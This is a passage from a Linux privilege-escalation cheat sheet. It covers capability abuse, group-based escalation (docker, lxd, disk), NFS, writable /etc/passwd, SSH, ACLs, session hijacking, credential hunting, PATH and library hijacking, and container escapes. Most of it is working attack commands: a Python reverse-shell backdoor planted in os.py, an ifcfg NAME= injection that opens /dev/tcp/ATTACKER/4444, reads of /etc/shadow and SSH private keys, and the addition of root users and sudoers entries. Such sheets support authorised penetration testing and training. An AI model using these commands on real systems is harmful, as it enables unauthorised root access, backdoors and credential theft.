python3 -c 'import os; os.chmod("/etc/shadow",0o666)'
cat /etc/shadow
```

### cap_setfcap — Grant Capabilities to Binaries
```python
import ctypes, sys
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")
libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p, ctypes.c_void_p]
cap = b'cap_setuid+ep'
path = sys.argv[1].encode()
cap_t = libcap.cap_from_text(cap)
libcap.cap_set_file(path, cap_t)
# python setcapability.py /usr/bin/python2.7
```

### cap_kill — Kill / Signal Processes
```bash
# Send SIGUSR1 to a Node.js root process → opens debugger
kill -s SIGUSR1 <nodejs-pid>
# Connect to ws://127.0.0.1:9229/<id>
```

### cap_net_raw — Sniff Traffic
```bash
getcap -r / 2>/dev/null | grep net_raw
# If tcpdump has cap_net_raw: full packet capture as non-root
tcpdump -i any -s 0 -n -w /tmp/cap.pcap
```

### cap_sys_chroot — Escape Chroot
Enables `chroot(2)` → can escape via known techniques:
- https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf
- https://github.com/earthquake/chw00t/

### Empty Capability Set = Runs as Root
```bash
getcap myelf
# myelf =ep   ← empty set, not root-owned, no SUID — still runs as root!
```

### Docker Default Capabilities
```bash
docker run --rm -it r.j3ss.co/amicontained bash
# Shows BOUNDING set: chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap
```

### Manage Capabilities
```bash
# Set capability on binary
setcap cap_net_raw+ep /usr/sbin/tcpdump

# Remove all capabilities
setcap -r /path/to/binary

# Drop capability for a command test
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

---

## Interesting Groups

### docker group
```bash
id | grep docker
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
docker run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
```

### lxd/lxc group
```bash
# Build Alpine image and mount host filesystem
git clone https://github.com/saghul/lxd-alpine-builder.git
./build-alpine
lxc image import ./alpine-*.tar.gz --alias myimage
lxc init myimage mycontainer -c security.privileged=true
lxc config device add mycontainer mydevice disk source=/ path=/mnt/root recursive=true
lxc start mycontainer
lxc exec mycontainer /bin/sh
# Now you have root on host filesystem at /mnt/root
```

### disk group
```bash
# Direct disk access without root
df -h     # find the disk device
debugfs /dev/sda1
# debugfs: cat /etc/shadow
# debugfs: cat /root/.ssh/id_rsa
```

### adm group
```bash
# Can read log files — useful for credential hunting
cat /var/log/auth.log | grep -i password
aureport --tty | grep -E "su |sudo "
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

### video group
```bash
# Capture framebuffer
cat /dev/fb0 > /tmp/screen.raw
# May contain sensitive information on screen
```

### shadow group
```bash
cat /etc/shadow
```

### sudo / wheel group
```bash
# Direct sudo access
sudo -l
sudo su -
```

---

## NFS Privilege Escalation (no_root_squash)

```bash
# Check NFS exports on victim
cat /etc/exports
showmount -e <target>

# If no_root_squash is set for a share, mount from attacker as root and create SUID binary
# On attacker (as root):
mount -t nfs <target>:/share /tmp/nfsmount
cp /bin/bash /tmp/nfsmount/bash
chmod +s /tmp/nfsmount/bash

# On victim (as any user):
/share/bash -p   # root shell
```

---

## Writable /etc/passwd

```bash
# Generate password hash
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'

# Add root-equivalent user
echo 'hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash' >> /etc/passwd
su hacker    # password: hacker

# Passwordless (WARNING: degrades security)
echo 'dummy::0:0::/root:/bin/bash' >> /etc/passwd
su - dummy
```

---

## SSH

### ForwardAgent Exploitation
```bash
# If SSH ForwardAgent is enabled and you compromise an intermediary host,
# you can use the forwarded agent to hop to other hosts the original user can reach
ssh-add -l    # list forwarded keys on the hop host
ssh -A user@nexthost
```

### Debian OpenSSL Predictable PRNG (CVE-2008-0166)
All keys generated on Debian/Ubuntu (Sept 2006 – May 2008) had only 32,768 possible values.
Precomputed keys: https://github.com/g0tmi1k/debian-ssh

### SSH Config Enumeration
```bash
cat /etc/ssh/sshd_config | grep -v "^#" | grep -v "^$"
# Look for: PermitRootLogin, PasswordAuthentication, AuthorizedKeysFile, AllowAgentForwarding
cat ~/.ssh/config 2>/dev/null
ls -la ~/.ssh/
cat ~/.ssh/known_hosts
cat ~/.ssh/authorized_keys
```

---

## ACLs

```bash
# Check ACLs on sensitive paths
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null

# Set ACL
setfacl -m u:kali:rw file.txt

# Remove ACL
setfacl -b file.txt
```

### Hidden ACL Backdoor on sudoers drop-ins
```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
# If user has rw- via ACL despite mode 440:
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

---

## Open Shell Sessions

### Screen Hijacking
```bash
screen -ls
screen -ls <username>/
ls /run/screen/ /var/run/screen/ 2>/dev/null

# Attach (may need root for other users' sessions on modern systems)
screen -dr <session>
screen -x [user]/[session-id]
```

### tmux Hijacking
```bash
tmux ls
ps aux | grep tmux
tmux -S /tmp/dev_sess ls

# Attach
tmux attach -t myname
tmux attach -d -t myname

# Non-default socket
ls -la /tmp/dev_sess
tmux -S /tmp/dev_sess attach -t 0
```

---

## Interesting Files & Credential Hunting

### Profile Files (Writable = Privesc on Next Login)
```bash
ls -l /etc/profile /etc/profile.d/
cat ~/.bash_profile ~/.bash_login ~/.profile ~/.bashrc ~/.zshrc 2>/dev/null
```

### passwd / shadow
```bash
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
cat /etc/shadow /etc/shadow- /etc/gshadow /etc/gshadow- /etc/spwd.db /etc/security/opasswd 2>/dev/null

# Hashes in /etc/passwd (inline, not shadowed)
grep -v '^[^:]*:[x\*]' /etc/passwd 2>/dev/null
```

### Common Credential Files
```bash
find / -type f \( \
  -name "*_history" -o \
  -name ".sudo_as_admin_successful" -o \
  -name ".profile" -o \
  -name "*bashrc" -o \
  -name "httpd.conf" -o \
  -name "*.plan" -o \
  -name ".htpasswd" -o \
  -name ".git-credentials" -o \
  -name "*.rhosts" -o \
  -name "hosts.equiv" -o \
  -name "Dockerfile" -o \
  -name "docker-compose.yml" \
\) 2>/dev/null
```

### Backups
```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp \
  -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### SQLite DBs
```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

### Recently Modified Files
```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" 2>/dev/null
```

### Web Files
```bash
ls -alhR /var/www/ /srv/www/htdocs/ /opt/lampp/htdocs/ 2>/dev/null
```

### Interesting Folders
```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### Files Writable by Me or World-Writable
```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME

for g in `groups`; do
  find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME
done
```

### Files Writable by World-Root Owned
```bash
find / -writable -user root -type f 2>/dev/null
```

### Hidden Files
```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

---

## Writable Files

### Python Library Hijacking
```bash
# Find writable Python libraries
find / -path "*/site-packages/*.py" -writable 2>/dev/null

# Backdoor os.py (add to end of file)
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("ATTACKER",5678))
os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)
p=subprocess.call(["/bin/sh","-i"])
```

### Logrotate Exploitation (logrotten — logrotate <= 3.18.0)
```bash
# Requires write access to log file or parent directory
# https://github.com/whotwagner/logrotten
./logrotten -p /tmp/payload /var/log/application/application.log
```

### /etc/sysconfig/network-scripts/ (CentOS/RHEL)
```bash
# If you can write an ifcfg-* file:
cat > /etc/sysconfig/network-scripts/ifcfg-1337 << 'EOF'
NAME=Network /bin/bash -i >& /dev/tcp/ATTACKER/4444 0>&1
ONBOOT=yes
DEVICE=eth0
EOF
# The part after the space in NAME= is executed as root by NetworkManager
```

### Tomcat/Service Config
```bash
# If you can modify a systemd service file:
grep -r "ExecStart" /etc/systemd/system/ 2>/dev/null
# Change to: ExecStart=/path/to/backdoor
```

---

## PATH Hijacking

```bash
# Check if any folder in PATH is writable
for p in $(echo $PATH | tr ':' '\n'); do
  ls -ld "$p" 2>/dev/null
done

# If /home/user/bin is writable and comes first in PATH:
echo '#!/bin/bash' > /home/user/bin/ls
echo 'chmod +s /bin/bash' >> /home/user/bin/ls
chmod +x /home/user/bin/ls
# Wait for root to run `ls` or any script that calls `ls` without abs path
bash -p
```

---

## Drives / Mounts

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#"
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
(df -h || lsblk)
```

---

## D-Bus

D-Bus uses an allow/deny policy model. Policies without user/group apply universally.

```bash
# Enumerate D-Bus services
busctl list
dbus-send --system --print-reply --dest=org.freedesktop.DBus / org.freedesktop.DBus.ListNames

# Check policy files
cat /etc/dbus-1/system.d/*.conf
```

If a service runs as root and exposes methods callable by your user, you may inject commands.

---

## Containerd (ctr) Privilege Escalation

```bash
# If ctr is accessible:
ctr images pull docker.io/library/ubuntu:latest
ctr run --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/ubuntu:latest root chroot /host bash
```

---

## RunC Privilege Escalation

```bash
# If runc is accessible and you can write to /etc/runc or container rootfs:
# CVE-2019-5736 — runc container breakout via /proc/self/exe overwrite
```

---

## Interesting Groups — Quick Reference

| Group | Impact | Method |
|-------|--------|--------|
| docker | Full root via container | Mount host FS in container |
| lxd/lxc | Full root | privileged container + disk mount |
| disk | Raw disk read | debugfs /dev/sdX → read /etc/shadow |
| adm | Log access | Read auth logs for credentials |
| shadow | Read /etc/shadow | cat /etc/shadow |
| video | Framebuffer access | cat /dev/fb0 |
| sudo/wheel | Direct sudo | sudo -l / sudo su |
| docker socket | Same as docker group | curl via /var/run/docker.sock |

---

## Automated Enumeration — Summary

| Tool | Command | Best For |
|------|---------|---------|
| LinPEAS | `./linpeas.sh` | Comprehensive; color-coded by severity |
| LinEnum | `./LinEnum.sh -t` | Good summary output |
| LSE | `./lse.sh -l 2` | Level-based, interactive |
| pspy | `./pspy64` | Process monitoring without root |
| linux-exploit-suggester | `./les.sh` | Kernel CVE matching |
| FallOfSudo | `python3 FallofSudo.py` | Sudo rule exploitation |
| LaZagne | `python3 laZagne.py all` | Stored password recovery |

---

## References

- https://gtfobins.github.io/
- https://gtfoargs.github.io/
- https://github.com/carlospolop/PEASS-ng (LinPEAS)
- https://github.com/rebootuser/LinEnum
- https://github.com/CyberOne-Security/FallofSudo
- https://github.com/nongiach/sudo_inject
- https://github.com/DominicBreuker/pspy
- https://github.com/mzet-/linux-exploit-suggester
- https://github.com/lucyoa/kernel-exploits
- https://github.com/AlessandroZ/LaZagne
- https://github.com/whotwagner/logrotten
- https://github.com/huntergregal/mimipenguin
- https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/
- https://rich-sec.github.io/secnotes/cheatsheets/linuxprivesc.html
- HackTricks: https://book.hacktricks.xyz/linux-hardening/privilege-escalation
